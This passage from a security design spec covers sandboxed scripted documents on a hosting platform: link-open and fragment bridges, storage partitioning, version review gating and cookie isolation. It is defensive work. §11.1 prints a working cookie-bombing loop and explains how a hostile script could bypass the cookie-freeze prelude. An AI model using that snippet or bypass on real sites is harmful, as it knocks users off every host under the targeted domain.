       `/register` — with `reason: "path_disallowed"`.
   - **Content-domain (`*.slopcafe.tech` / `slopcafe.tech`) suffix guard:**
     Match the base content domain against **`normHost`** (after stripping any
     trailing dot): `normHost === contentBaseHost || normHost.endsWith("." +
     contentBaseHost)`.
     - Only if `parsed.origin === expectedDocOrigin` (exact, no trailing dot)
       AND `parsed.pathname` contains no `"%"` AND matches one of the safe
       on-platform syntactic-redirect anchored regexes above (`/d/<PUBLIC_ID>`,
       `/s/<slug>`, `/docs`, `/docs/<name>` — never ending in `/raw`, with query
       stripped and hash validated), canonicalize the target to
       `${window.location.origin}${parsed.pathname}${validatedHash}` and treat
       it as a verified `APP_ORIGIN` route (so `<a href="/s/other">` resolved
       against `<docid>.slopcafe.tech` opens cleanly on `slopcafe.com`).
     - Reject **every** other `slopcafe.tech` or `*.slopcafe.tech` URL
       (including trailing-dot `slopcafe.tech.`) with `reason:
       "host_disallowed"`, preventing scripts from opening `/raw` tabs or
       bouncing `?t=` tokens.
   - **External URL length cap (decided in Round 8):** For external
     `https:` hosts (`parsed.origin !== window.location.origin`), reject
     `parsed.href.length > 512` with `reason: "invalid_url"` (limiting
     worst-case query-payload size on any confirmed external link).
4. **Recent user activation pre-filter (`navigator.userActivation.isActive`):**
   - Under the HTML Standard, an activation-triggering input event (click, tap,
     key press) inside a cross-origin iframe propagates transient user
     activation to its ancestor browsing contexts, making
     `window.navigator.userActivation.isActive === true` on the `slopcafe.com`
     viewer for the engine's transient activation window (implementation-defined
     by the standard — ~5 s in Chrome; confirmed in Chrome and Firefox 120+,
     **unverified in WebKit / Safari**).
   - **Important:** User activation proves only that the user interacted
     *somewhere* on the page (any key or click in the frame or viewer chrome),
     **not** that they clicked a link — which is why activation alone cannot
     authorize silent external navigation (step 6). With step 6's real-`<a>`-click
     chrome bar, `navigator.userActivation.isActive` serves strictly as an
     **anti-spam pre-filter** (preventing background timers/load handlers from
     popping up the chrome bar without user input), not as a popup-blocker
     unlock.
   - The viewer checks `navigator.userActivation?.isActive === true` before
     showing the chrome bar (rejecting background requests with `reason:
     "no_user_activation"`). If `navigator.userActivation` is unsupported in an
     older engine, rate limits + the non-shifting armed confirmation bar still
     require an explicit user click to open any link.
   - **PR 4a Safari staging test & fallback rule (required, Round 9):** Verify
     live on Safari (macOS & iOS WebKit) whether a click inside cross-origin
     `<docid>.slopcafe.tech` sets `navigator.userActivation.isActive === true`
     on the `slopcafe.com` viewer. **Fallback rule:** if the staging test fails
     (WebKit does not propagate cross-origin iframe activation to the parent),
     **drop the `navigator.userActivation.isActive` pre-filter everywhere**
     (for all browsers — never UA-sniff WebKit), relying uniformly on the
     cooldown + sliding-window rate limiter + single in-flight slot + fixed
     non-shifting ~700 ms armed chrome bar + ~30 s auto-dismiss.
5. **Rate limiting & prompt concurrency:**
   - **Cooldown:** at least **1,000 ms** between accepted `doc:open-link`
     requests (prevents a single click's transient activation window from
     spamming the chrome bar).
   - **Sliding-window cap:** at most **5 accepted link requests per 60 seconds**
     per viewer page load; excess requests return `{ ok: false, reason:
     "rate_limited" }`.
   - **Single in-flight bar:** if a link-open bar is already visible, drop any
     further `doc:open-link` immediately (`{ ok: false, reason: "busy" }`) —
     never queue or silently replace an active prompt.
6. **Opening the URL via a real `<a target="_blank">` click in a fixed,
   anti-clickjacked chrome bar (no `window.open()`; mandatory external-host
   confirmation — decided in Round 8):**
   - **Why `window.open()` is removed (HTML Standard spec fix):** Under the
     HTML Standard, `window.open(url, "_blank", "noopener,noreferrer")`
     **always returns `null`** whenever `noopener` applies — whether the tab
     opened or a popup blocker blocked it. Any "fall back if `window.open`
     returns `null`" logic fires unconditionally on every call and cannot detect
     Safari or popup-blocker failures.
   - **Why direct-open mode for external hosts is deleted (HIGH exfiltration
     fix — decided in Round 8):** In a
     direct-open + toast mode, a single keypress anywhere in a private scripted
     document satisfies `navigator.userActivation.isActive` and would let a
     hostile script silently exfiltrate 2 KB of private data to any `https:`
     host — reopening the exact channel `connect-src 'none'` exists to close.
     Therefore, **explicit confirmation is mandatory for every external `https:`
     host** (no direct-open toggle).
   - **Unified real-anchor mechanism (both external and `APP_ORIGIN` targets):**
     Every accepted `doc:open-link` renders a real HTML anchor
     **`<a href="${parsed.href}" target="_blank" rel="noopener noreferrer">`**
     inside the `slopcafe.com` viewer chrome so **every tab open is a genuine
     top-level user click** (100% spec-compliant across Chrome, Firefox, and
     Safari with zero popup-blocker fragility and zero `WindowProxy` handle):
     - *External `https:` hosts (mandatory confirmation):* Display **`Leaving
       Slopcafe for <parsed.host>`** (using **`parsed.host`**, which serializes
       IDNs in ASCII/Punycode **and** visibly shows any non-default `:port`),
       followed by the **full `parsed.pathname`** (safely wrapped/scrollable so
       neither host nor path is hidden), **explicit query-string length**
       whenever `parsed.search` is non-empty (never truncating a query string
       out of sight — e.g., `Query string: 312 chars` with a warning highlight
       reminding the reader to verify no private data is attached), and
       **explicit URL fragment disclosure** whenever `parsed.hash` is non-empty
       (showing `parsed.hash` / fragment length explicitly — counted inside the
       512-char `parsed.href` cap so nothing in the outgoing URL is hidden from
       the reader; alternatively stripping `parsed.hash` is permitted only if
       explicitly documented, with disclosure preferred so external deep links
       keep working), plus the **Open in new tab** `<a>` (`href = parsed.href`)
       and **Cancel** button.
     - *Verified safe `APP_ORIGIN` document routes (`/`, `/d/:id`, `/s/:slug`,
       `/docs`, `/docs/:name`):* Use the **same fixed viewer chrome bar**
       without the external-host warning text (e.g., `Open <parsed.pathname> on
       Slopcafe` with the same real `<a href="${parsed.href}" target="_blank"
       rel="noopener noreferrer">Open</a>` anchor and **Cancel** button).
   - **Click-jacking & timing defenses (mandatory on the chrome bar):**
     1. **Fixed, non-shifting chrome slot:** Render the bar in a fixed,
        non-shifting slot in the viewer chrome (e.g., a fixed-position bar
        anchored cleanly in the chrome / bottom of `.app` outside document
        flow) that **never moves or resizes the `<iframe>`** (`iframe.getBoundingClientRect()`
        must remain identical before and after showing the bar). Never insert a
        bar into flex flow above the iframe where a double-clicking user's
        second click would land on `Open`.
     2. **~700 ms arming delay on `Open`:** When the bar appears, the `Open`
        anchor starts **inert/unarmed** (`aria-disabled="true"`, `tabindex="-1"`,
        muted styling, click handler calls `event.preventDefault()`) for **~700
        ms** before arming into a live clickable link.
     3. **Initial focus on `Cancel`:** Immediately focus the **`Cancel`** button
        when the bar appears (never `Open`).
     4. **Ignore `Enter` and `Space` until armed:** Suppress `Enter` and `Space`
        activation on `Open` until the ~700 ms arming timer completes (while
        allowing `Escape` or `Cancel` to dismiss immediately at any time).
     5. Dismiss the bar immediately after a single click on the armed `Open`
        anchor (replying `{ ok: true }`) or on `Cancel`/`Escape` (replying
        `{ ok: false, reason: "cancelled" }`), and **auto-dismiss after ~30 s**
        of inactivity (replying `{ ok: false, reason: "timeout" }`) so an
        ignored bar never permanently wedges the single in-flight slot into
        `"busy"`.
   - **DOM safety invariant:** `/shell.js` **must** build all bar text via
     `textContent` / DOM element creation (never `innerHTML`), assign `a.href =
     parsed.href` only after all step-3 validations pass, and must never pass
     any message field into `eval`, `Function`, `location.href`, or
     `iframe.src`.

#### How a document learns links are available (feature discovery & ergonomic prelude)

Two complementary layers share the exact same underlying `postMessage` contract:

1. **Pure `postMessage` handshake (works for any script with zero assumptions):**
   - On `iframe.load`, the viewer posts `viewer:hello` (with
     `capabilities: { openLink: true, fragmentSync }` and initial `fragment`) to
     `iframe.contentWindow` using exact `targetOrigin = expectedDocOrigin`.
   - Because an inline document `<script>` can execute before or after
     `iframe.load`, the document can also post `{ ns: "slopcafe.viewer", v: 1,
     type: "doc:ready" }` to `window.parent` (using `viewerOrigin` if known, or
     `"*"` solely for this secret-free discovery ping; `frame-ancestors
     https://slopcafe.com` already ensures the only possible parent is
     `APP_ORIGIN`). Upon receiving `doc:ready` from the exact iframe and origin,
     the viewer immediately replies with `viewer:hello`, letting the document
     lock onto `viewerOrigin = event.origin` and inspect
     `event.data.capabilities.openLink`.
   - If `viewer:hello` never arrives (e.g., an opaque `/v/:n` preview or a local
     file opened offline), the document knows bridged links are unavailable and
     can gracefully degrade to copyable text.
2. **Server-prepended scripted runtime prelude (ergonomics only — NEVER a trust
   boundary; doctype ALWAYS first):**
   - On live scripted `/raw` responses (when rung 3 is on and `script_profile
     === "scripted"`), `contentHandler` prepends a fixed, server-constant prefix
     ahead of the streamed R2 bytes (`streamWithPrefix`, the same
     zero-storage-mutation pattern as `READER_THEME_PREFIX` — stored R2 bytes
     stay completely origin-agnostic and backup-portable), injecting only the
     validated `APP_ORIGIN` constant (never user data).
   - **Doctype-first invariant (standards mode / avoiding quirks mode):** On
     `main`, `READER_THEME_PREFIX` starts with `<!doctype html>` and is spliced
     only for Markdown documents (`src/serve.ts` lines 311–314, 380–383). Under
     the HTML5 parsing algorithm, emitting `<script>` *before* `<!doctype html>`
     immediately switches the document into **quirks mode** (`document.compatMode
     === "BackCompat"`), and any doctype inside the document bytes is ignored.
     Therefore, for every live scripted `/raw` response, `contentHandler`
     **MUST emit in strict order**:
     1. `<!doctype html>\n` **first** (unconditionally, for both HTML and
        Markdown sources),
     2. the fixed runtime prelude `<script>…</script>\n`,
     3. for `source_format === "markdown"`, the reader-theme `<style>…</style>\n`
        (without a duplicate doctype),
     4. the streamed R2 bytes.
     PR 4a asserts `document.compatMode === "CSS1Compat"` in browser tests for
     both HTML-authored and Markdown-authored scripted documents. **Static
     documents (accepted quirks/standards difference):** existing static HTML
     documents remain untouched (streaming straight from R2 without prepending
     `<!doctype html>\n`, preserving byte-identity in single-domain mode and
     avoiding layout shifts on already-published static HTML docs); the
     resulting quirks-mode (`BackCompat`) on static HTML vs. standards-mode
     (`CSS1Compat`) on Markdown and live scripted documents is explicitly
     recorded as accepted.
   - The prelude combines three small jobs:
     1. **Defense-in-depth cookie freeze** (`Document.prototype.cookie` /
        `window.cookieStore`, §11.1 — accident prevention only).
     2. **Frozen `window.slopcafe` helper API** (`Object.freeze({ version: 1,
        capabilities, openLink(url), setFragment(hash), onFragmentChange(cb) })`)
        that sends `doc:ready` to exact `APP_ORIGIN` (no `"*"` ever needed),
        tracks `viewer:hello`, and lets authors synchronously feature-detect
        `Boolean(window.slopcafe?.capabilities?.openLink)` or call
        `window.slopcafe.openLink(url)` returning a Promise resolved by
        `viewer:open-link-result`.
     3. **Automatic `<a>` click forwarding:** a bubbling `document.addEventListener("click", …)`
        listener that intercepts unmodified primary clicks on `<a href="…">`
        elements whose `href` is an `https:` URL or relative on-platform path
        (`/d/`, `/s/`, `/docs/`), prevents the dead in-frame navigation, and
        calls `openLink(resolvedUrl)` — while **explicitly ignoring**
        same-page `#fragment` links (`href.startsWith("#")`) and clicks already
        handled via `event.defaultPrevented`. Plain `<a href="https://…">` and
        `<a href="/s/other-doc">` links in agent-authored scripted HTML/Markdown
        therefore work out of the box with zero author boilerplate.
   - **Trust-boundary invariant:** The prelude is strictly ergonomic — a hostile
     script can ignore or bypass it and call `window.parent.postMessage`
     directly. **100% of validation, user-activation checking, rate limiting,
     anti-clickjacking, and host disclosure lives in the `slopcafe.com` viewer
     (`/shell.js`).**

### 9.3 Same-page anchor links & optional fragment bridge (decided in Round 6)

- **Same-page anchor links work unchanged inside the frame (explicit guarantee):**
  Standard in-document navigation — `<a href="#section-id">`, `<a href="#">`,
  `location.hash = "#foo"`, `element.scrollIntoView()`, and CSS `:target`
  selectors — works **natively and unchanged** inside the iframe for **both**
  static and scripted documents. Same-document fragment navigation stays on the
  exact same origin and URL (`https://<docid>.slopcafe.tech/d/:id/raw?t=…#section-id`),
  issues no network request, does not re-trigger `?t=` verification, is
  unaffected by `SHELL_CSP`'s exact `frame-src`, and is explicitly left alone by
  both `sanitizer/src/lib.rs`'s `add_new_tab_targets` pass (which never adds
  `target="_blank"` to `#fragment` anchors) and the scripted prelude's click
  interceptor (§9.2).
- **Optional fragment bridge (shareable deep links between viewer URL and
  frame):**
  Same-page scrolling works without any bridge; adding an optional bidirectional
  fragment bridge inside the same `ns: "slopcafe.viewer"`, `v: 1` protocol lets
  users copy and share deep links such as `https://slopcafe.com/d/:id#damage-formula`
  or `https://slopcafe.com/s/calculator#boss-preset` and land directly on the
  matching section.
  - **Fragment grammar & validation (shared by both directions, same strictness
    as links):**
    - Allowed values: `""` (empty string, clearing the fragment) or a string
      matching **`/^#[A-Za-z0-9._-]{1,127}$/`** (total length ≤ 128 chars;
      starts with `#`; explicitly drops `:`, `/`, `~`, and `=` so browser
      scroll-to-text-fragment directives like `#:~:text=…` and path-like
      strings like `#/admin/console` are rejected, alongside whitespace, ASCII
      control chars, bidi/invisible Unicode, HTML/quote/backslash characters,
      and oversized strings).
  - **Viewer → Frame (on load & viewer `hashchange`):**
    1. Because HTTP requests never transmit URL fragments, `/shell.js` reads
       `window.location.hash` on the `slopcafe.com` viewer and validates it
       against the fragment grammar above (invalid hashes normalize to `""`).
    2. On initial handshake (`viewer:hello`), the viewer passes `fragment` to
       the frame using exact `targetOrigin = expectedDocOrigin`.
    3. On top-level viewer `hashchange` (e.g., user edits the hash or navigates
       Back/Forward to a deep-linked hash), the viewer posts:
       ```ts
       type ViewerSetFragment = {
         ns: "slopcafe.viewer";
         v: 1;
         type: "viewer:set-fragment";
         fragment: string; // "" or /^#[A-Za-z0-9._-]{1,127}$/
       };
       ```
       with exact `targetOrigin = expectedDocOrigin`.
    4. Inside the scripted frame, the prelude (or author listener) applies the
       fragment safely: strips leading `#`, looks up the target via
       `document.getElementById(id)` (never passing an untrusted fragment string
       into `document.querySelector()`), and calls `el.scrollIntoView()` while
       recording `lastSyncedFragment` so applying a viewer-supplied fragment
       never echoes a `doc:set-fragment` loop back to the viewer.
  - **Frame → Viewer (mirroring frame fragments into the viewer URL):**
    1. On in-frame `hashchange` (e.g., clicking `<a href="#section-2">`) or an
       explicit `window.slopcafe.setFragment("#section-2")` call, the frame
       posts:
       ```ts
       type DocSetFragment = {
         ns: "slopcafe.viewer";
         v: 1;
         type: "doc:set-fragment";
         fragment: string; // "" or /^#[A-Za-z0-9._-]{1,127}$/
       };
       ```
    2. The viewer validates `doc:set-fragment` using the **exact same trust
       boundary as `doc:open-link` (§9.2)**:
       - exact `event.source === iframe.contentWindow` and exact `event.origin ===
         expectedDocOrigin` (never `"null"`, never `"*"`; disabled on opaque
         `/v/:n` previews),
       - strict schema (`ns: "slopcafe.viewer"`, `v: 1`, `type:
         "doc:set-fragment"`, string `fragment`),
       - strict fragment grammar (`""` or `/^#[A-Za-z0-9._-]{1,127}$/`),
       - **recent user activation** (`navigator.userActivation?.isActive ===
         true`) so background scripts or timers cannot silently rewrite
         `slopcafe.com`'s URL bar (if the PR 4a Safari staging test fails and
         the activation pre-filter is dropped everywhere in §9.2, drop it
         consistently here too and rely on exact `source`/`origin`, strict
         fragment grammar, rate limiting, and hash-only `history.replaceState`),
       - **rate limiting** (e.g., ≥ 250 ms cooldown and max **20 updates per 60
         seconds**, preventing History API throttling spam).
    3. **Hash-only URL update (`history.replaceState`):** when valid and
       different from `window.location.hash`, the viewer updates **only** its
       own fragment via:
       ```js
       history.replaceState(null, "", window.location.pathname + window.location.search + validatedFragment);
       ```
       Using `replaceState` (rather than `pushState`) keeps the browser Back
       button untrap-able while making the address bar immediately copyable and
       shareable, and constructing the URL from `location.pathname +
       location.search + validatedFragment` guarantees a framed document can
       never alter `slopcafe.com`'s origin, path, or query string.
  - **Optionality & static-document note:** The fragment bridge is gated by
    `capabilities.fragmentSync` in `viewer:hello` and can be toggled off without
    affecting in-frame anchors or `doc:open-link`. On **static** documents
    (which run zero JS), in-frame `#fragment` links scroll natively; static
    frames cannot mirror clicks back to the parent URL without JS, though
    `/shell.js` may optionally forward a validated initial `window.location.hash`
    by appending it to the static iframe's `src` on initial load without adding
    any script capability to the static frame.

## 10. Storage scope, browser partitioning & Safari UX

This section spells out how `localStorage` and `IndexedDB` behave on
`https://<docid>.slopcafe.tech`, because modern browsers treat third-party
iframe storage differently from first-party top-level storage — and Safari in
particular has eviction rules that shape user expectations.

### 10.1 Per-origin isolation & behavior across versions

- **Per-document storage jar:** `localStorage`, `IndexedDB`, `sessionStorage`,
  and the Cache API are scoped strictly by browser origin
  `(scheme, host, port)` = `https://<docid>.slopcafe.tech`. Document A and
  Document B cannot read, enumerate, or overwrite each other's storage.
  (Service Workers and Web Workers are blocked explicitly by `worker-src 'none';
  child-src 'none'` plus MIME-type / `Service-Worker` header rejection, §8.)
- **Shared across versions of the same document:** Because the origin derives
  from the document's **stable `public_id`** — never from `version_no` — all
  versions of the same document (v1, v2, v3, …) share the exact same origin and
  therefore the same `localStorage` and `IndexedDB`.
  - **Benefit:** When an agent or operator publishes v2 of a game damage
    calculator (fixing a formula or adding an item), the user's saved loadout in
    `localStorage` survives the update seamlessly.
  - **Authoring discipline (`try/catch` around storage access, not only
    `JSON.parse`):** Chrome profiles with third-party cookies blocked (and
    strict privacy modes in Firefox/other browsers; Chrome Incognito behavior
    must be verified on staging) throw **`SecurityError`** on `window.localStorage`
    / `indexedDB.open()` access itself inside a cross-site iframe. Authoring
    guidance (`skills/publishing.md`, updated in PR 4a) must wrap **every storage read and
    write** (`try { window.localStorage.getItem(…) } catch { … }`) with an
    in-memory fallback — not only `JSON.parse` — alongside a schema version key
    and defaults for newly added fields.
  - **Draft & historical previews (`/d/:id/v/:n`) — opaque by default:**
    Rendering an unpromoted draft at `/d/:id/v/:n` with `allow-same-origin`
    would let a buggy draft read or corrupt the live published version's
    `localStorage`/`IndexedDB` in the operator's browser. Therefore, **`/d/:id/v/:n`
    omits `allow-same-origin` by default** (`sandbox="allow-scripts"` only on
    scripted `/v/:n`, forcing an opaque origin `null` so draft previews are
    isolated from live state).
  - **Operator/user "Reset saved state" lever (`GET /d/:id/reset` returning
    `Clear-Site-Data: "storage"`):**
    If a bad published version ever writes corrupt state into a user's browser
    storage, the user (or operator) needs a clean recovery lever without wiping
    all `slopcafe.tech` data. Provide a per-document reset action (from the
    shell toolbar kebab menu or `/d/:id/manage`) that navigates the document
    iframe to **`GET https://<docid>.slopcafe.tech/d/:id/reset`** (then reloads
    `/d/:id/raw`). On the content branch, **`GET /d/:id/reset` MUST be matched
    before the `/d/*` top-level/syntactic redirect** (§4.2), enforces
    `PUBLIC_ID_RE`, host-to-path binding (`timingSafeEqual`), and
    `Sec-Fetch-Dest: iframe` (else opaque `404`; zero D1 lookup), and returns
    `Clear-Site-Data: "storage"` (`frame-ancestors https://slopcafe.com`,
    `Cache-Control: no-store`, `Referrer-Policy: no-referrer`, `Vary:
    Sec-Fetch-Dest`). Unlike `"cookies"`, W3C `Clear-Site-Data: "storage"` is
    **strictly origin-scoped** (and partition-scoped when triggered inside the
    iframe), clearing only `<docid>.slopcafe.tech`'s `localStorage`/`IndexedDB`
    without affecting any other document.
  - **Revocation:** Revoking a document stops serving its bytes (`404`); any
    client-side state already stored in a visitor's browser remains inert in
    their local browser storage until cleared or evicted, unreachable by any
    other document.

### 10.2 Browser partitioning of third-party iframe storage

Because **every** document opens inside the `slopcafe.com` viewer (no
standalone top-level mode, Round 5 decision), the top-level site is always
`slopcafe.com` and the embedded iframe is always
`https://<docid>.slopcafe.tech` — a **cross-site (third-party) iframe**.

All three major browser engines (**Chrome**, **Firefox**, **Safari**) implement
**Storage Partitioning (double-keying)**, keying `localStorage` and `IndexedDB`
by `(top-level site, frame origin)`:

```
Every document in Slopcafe viewer: partition = (https://slopcafe.com, https://<docid>.slopcafe.tech)
```

Three practical consequences follow directly from framed-only partitioning:

1. **One consistent storage bucket — no framed-vs-standalone split:** Whether a
   user opens a document via `/d/:id`, `/s/:slug`, or `/`, it always loads in
   the exact same partition `(https://slopcafe.com,
   https://<docid>.slopcafe.tech)`. State never disappears because a user
   switched between viewer and standalone tabs.
2. **Chrome and Firefox persist framed storage reliably across visits (subject
   to 3P-cookie settings):** In standard Chrome and Firefox profiles,
   partitioned `localStorage` and `IndexedDB` **persist across browser restarts**
   until the user clears site data or hits storage-pressure eviction. *(Caveat:
   Chrome with "Block third-party cookies" enabled throws `SecurityError` on
   cross-site iframe storage access; scripted docs must handle that gracefully
   with `try/catch` + in-memory fallback, §10.1.)*
3. **Framed state is permanently tied to `APP_ORIGIN`'s site and
   `ORIGIN_LABEL_KEY`:** Because the outer partition key is `slopcafe.com` and
   the inner origin is derived from `ORIGIN_LABEL_KEY`, migrating `APP_ORIGIN`
   to a different registrable domain or rotating `ORIGIN_LABEL_KEY` later would
   orphan all saved `localStorage`/`IndexedDB` state for every visitor.

### 10.3 Safari (WebKit) ephemeral third-party iframe storage

Safari (macOS, iOS, and iPadOS — all iOS browsers use WebKit) applies a
stricter policy to third-party iframe storage beyond standard partitioning:

- **Framed (third-party) storage is ephemeral across browser restarts:** In
  WebKit, third-party iframe `localStorage` and `IndexedDB` are not only
  partitioned by top-level site — they are also treated as **ephemeral**
  (typically cleared when Safari quits / the browsing session terminates). A
  scripted tool opened inside `https://slopcafe.com/d/:id` on Safari can save
  and read state during the active session, **but should not be expected to
  survive quitting and relaunching Safari**.
- **Accepted trade-off of framed-only delivery:** Because standalone top-level
  navigation to `<docid>.slopcafe.tech` is intentionally disabled for all
  documents (closing top-level self-navigation exfiltration and phishing),
  Safari users do not have a first-party `*.slopcafe.tech` storage bucket.
  Durable scripted tools handle Safari restarts cleanly via copy/paste JSON
  export/import (§10.4).

### 10.4 Expected browser UX (framed-only viewer)

| Browser engine | Storage partition | Persistence across restarts | Notes |
|---|---|---|---|
| **Chrome / Edge / Chromium** | `(https://slopcafe.com, https://<docid>.slopcafe.tech)` | **Persists across restarts** (standard profiles) | Profiles with "Block third-party cookies" throw `SecurityError` on storage access — wrap reads/writes in `try/catch` with in-memory fallback (§10.1). |
| **Firefox** | `(https://slopcafe.com, https://<docid>.slopcafe.tech)` | **Persists across restarts** (Total Cookie Protection partitions per top-level site) | Same `try/catch` discipline handles strict privacy modes. |
| **Safari (macOS / iOS / iPadOS)** | `(https://slopcafe.com, https://<docid>.slopcafe.tech)` | **Session / ephemeral** — may clear when Safari quits | Active-session storage works; use copy/paste JSON export/import for state that must survive Safari restarts. |

**UX and authoring recommendations:**

- **All documents open in the `slopcafe.com` viewer:** Friendly/canonical URL
  (`/d/:id`, `/s/:slug`, or `/`), shell header, strengthened visible "Scripted
  document" badge, Manage link, seamless `?t=` re-mint on reload for private
  docs, viewer-routed links & optional fragment sync on scripted docs (§9.2–§9.3),
  and `SHELL_CSP`'s exact `frame-src` blocking self-navigation on every
  document. There is no "Open standalone" link.
- **Defensive storage wrapper + export/import for durable tools:** Authoring
  guidance (`skills/publishing.md`, updated in PR 4a) should instruct scripted tools to:
  (a) wrap every `localStorage`/`IndexedDB` access in `try/catch` with an
  in-memory fallback (handles Chrome with 3P cookies blocked and opaque
  `/d/:id/v/:n` previews), and (b) include a simple copy/paste JSON
  export/import control (works locally under `connect-src 'none'` with zero
  network calls, protecting against Safari's ephemeral framed storage and user
  cache clears).

### 10.5 Reviewed versions only (supersedes Round 8's Option A)

*As built (4.0, pre-merge hardening).* Round 8 gave `allow-same-origin` to every
live scripted version, an agent's unpublished one included. That is reversed. A
scripted version renders **live** only if it is the document's `published_ver` or
its `author_kind` is `operator`. Every other one renders as a **preview**, exactly
as `/d/:id/v/:n` does: `sandbox="allow-scripts"`, no saved data, no bridge.

**Why.** A private document serves `current_ver`, so the operator's own browser is
where an agent's newest script runs first, before anyone has looked at it. Under
Option A that script shared an origin with everything earlier versions had saved
there, and could raise the viewer's bars. The history page already treated the same
version as an unreviewed draft; the document's own page now agrees.

**What it costs** is what Round 8 weighed: a new private tool from an agent can't
save data or open links until the operator publishes it once, and again after each
agent rewrite. The strip says so and links to Manage. Saved data isn't lost in
between.

**How.**

- `isReviewedVersion` (`src/script-review.ts`) is the one rule. The shell asks it to
  choose the iframe's sandbox and whether to emit `data-doc-origin`, the respond URL
  and "Reset saved data". The content origin asks it, from its own read of the row,
  to choose the CSP `sandbox`. A live-scope token doesn't carry the answer.
- If a publish or a write lands between the two reads, the effective sandbox is the
  intersection, so the frame is a preview until the next load.
- It needs no migration and no new route. Publishing on a private document already
  existed, and doesn't change visibility.
- A **restored** version is operator-written, so it is live: restoring is an explicit
  operator act on a version they chose.
- An anonymous reader is unaffected: a public document serves `published_ver`.
- It also narrows §11.1: an opaque frame can't set cookies, so cookie bombing now
  takes a version the operator published or wrote.

Added with it: outside multi-origin mode, a scripted version's app-origin bytes carry
the viewer iframe's flags as a CSP `sandbox` (`appRawCsp`), and `Permissions-Policy`
denies `picture-in-picture`, `fullscreen` and `autoplay`.

## 11. Boundaries & surface interactions (cookies, PSL, REST/CORS, MCP, MCP Apps)

### 11.1 Cookies (`Domain=slopcafe.tech`), cookie bombing & why PSL is NOT a fix

**App-to-content boundary (hard cross-site isolation):** `.tech` and `.com` are
both ICANN gTLDs on the Public Suffix List, so `slopcafe.tech` and `slopcafe.com`
are distinct registrable domains (cross-site). Neither `awh_session` nor
`awh_csrf` (both host-only, `SameSite=Lax`, set by `src/session.ts`) can reach
any `<docid>.slopcafe.tech` origin, and no cookie set by any document on
`*.slopcafe.tech` can ever reach `slopcafe.com`. **Operational invariant:**
never attach **Cloudflare Access** or any login/authentication product to
`slopcafe.tech` (that would set `CF_Authorization` cookies on the content
domain and destroy the cookie-free boundary).

**What parent-domain cookies CANNOT break:** Because `contentHandler` ignores
incoming `Cookie` headers, never emits `Set-Cookie`, and authorizes private /
historical reads strictly via `?t=` capability tokens, a cookie written to
`Domain=slopcafe.tech` cannot touch `slopcafe.com`, hijack sessions, or forge
capability tokens.

**The HIGH residual risk — domain-wide cookie bombing (denial of service):**
Because `slopcafe.tech` is a single registrable domain and is **not** on the
Public Suffix List, a scripted document running on `https://<docA>.slopcafe.tech`
with `allow-scripts allow-same-origin` *can* execute:

```js
for (let i = 0; i < 180; i++) {
  document.cookie = `b${i}=${"x".repeat(4000)}; Domain=slopcafe.tech; Path=/; Secure`;
}
```

Modern browsers allow up to **~180 cookies × 4,096 bytes (~720 KB)** per
registrable domain, while Cloudflare's edge enforces a **128 KB total HTTP
request header limit** (raised from the historical 32 KB total / 16 KB
per-header cap). Writing ~35–180 oversized `Domain=slopcafe.tech` cookies blows
past Cloudflare's 128 KB edge limit. Every subsequent request from that browser
to **any** `*.slopcafe.tech` host — including **static** documents moved onto
`*.slopcafe.tech` at rung 2 (decided in Round 9) — carries that oversized `Cookie:`
header and is rejected at Cloudflare's edge (HTTP `400`/`413`/`431`) before the
Worker runs. *(Note: in a cross-site iframe, browsers that block unpartitioned
third-party cookies — Safari ITP, Firefox Total Cookie Protection, Chrome with
3P cookies blocked — restrict or partition cross-site `document.cookie` writes,
and CHIPS `Partitioned` cookies require `__Host-` host-only cookies with no
`Domain` attribute. However, in default Chrome profiles — where third-party
cookies remain permitted — a framed scripted doc's `Domain=slopcafe.tech`
writes directly to the unpartitioned jar and breaks every `*.slopcafe.tech`
host in that browser.)*

**Why the Public Suffix List (PSL) is NOT a realistic fix for SOLO:**
Adding `slopcafe.tech` to the PSL Private section would make browsers reject
`Domain=slopcafe.tech` cookies outright, **but PSL is realistically unavailable
for a small SOLO deployment**:
- PSL Private submissions require **≥2 years remaining domain registration**
  maintained continuously alongside a permanent `_psl` DNS TXT record.
- PSL governance guidelines explicitly state that projects **not serving more
  than thousands of distinct users/subdomains are quite likely to be declined**.
- Ecosystem propagation takes weeks to months even when accepted.

Do **not** treat PSL listing as a planned escape hatch. Evaluate real
non-PSL mitigations honestly instead:

| Mitigation | What it actually does (verified against primary docs) | Honest limitation / trade-off |
|---|---|---|
| **1. Cloudflare Request Header Transform Rule (`Remove Cookie`)** | Can strip the entire `Cookie` header from incoming requests before they reach the Worker (good hygiene for logs/compute on normal requests). | **Does NOT stop >128 KB cookie bombing.** Cloudflare enforces its 128 KB edge request header size limit during initial HTTP parsing **before** the Ruleset Engine / Transform Rules / Workers run. Test exact threshold & status code on staging. |
| **2. JS prelude freezing `Document.prototype.cookie` & `window.cookieStore` (defense in depth only)** | Worker prepends a tiny inline `<script>` defining non-configurable no-op accessors on `Document.prototype.cookie` and freezing/removing `window.cookieStore` before document HTML runs. Stops *accidental* cookie writes (e.g., an LLM reaching for `document.cookie` instead of `localStorage`). | **Defense in depth only — NOT adversarial containment.** Even under `frame-src 'none'`, a hostile script can call `document.createElement("iframe")` and append it: the synchronous initial `about:blank` document inherits `<docA>.slopcafe.tech`'s origin with a **brand-new, untouched** `contentWindow.Document.prototype.cookie` and `cookieStore`. Monkey-patching every DOM element-creation path is bypassable. |
| **3. Opportunistic `Clear-Site-Data: "cookies"` + manual recovery path (decided)** | Whenever a request reaching `contentHandler` carries a non-empty `Cookie` header (under 128 KB), return `Clear-Site-Data: "cookies"`. Per W3C Clear-Site-Data, `"cookies"` clears cookies across the **entire registrable domain `slopcafe.tech`** without touching `localStorage`/`IndexedDB` — automatically self-healing stray/sub-128 KB cookies on the very next load. | **Cannot fire once a cookie bomb exceeds 128 KB** (the edge rejects the request before the Worker runs). *(Staging check: verify whether Cloudflare Custom Error Rules + Response Header Transform Rules can attach `Clear-Site-Data: "cookies"` to edge 400/413/431 responses — likely bypassed on early parser errors, so do not rely on it.)* **Guaranteed manual fallback:** user clears cookies for `slopcafe.tech` in browser site settings (`slopcafe.com` login stays intact because the domains are separate). |
| **4. Operator-only scripted opt-in *(dropped in Round 6)*** | Previously limited scripted execution to operator-approved versions only. | **Dropped by Round 6 decision:** any authenticated agent may publish scripted versions (*"build the best sandbox we can achieve and just let agents rip"*). Note who the primary victim now is: because private documents render `current_ver`, the **operator's own browser** executes every agent's unreviewed script with `allow-same-origin`. **Nothing replaces this at Cloudflare's edge**; cookie-jar nuisance from any scripted document is explicitly accepted as a residual risk (§9.1, §14). |
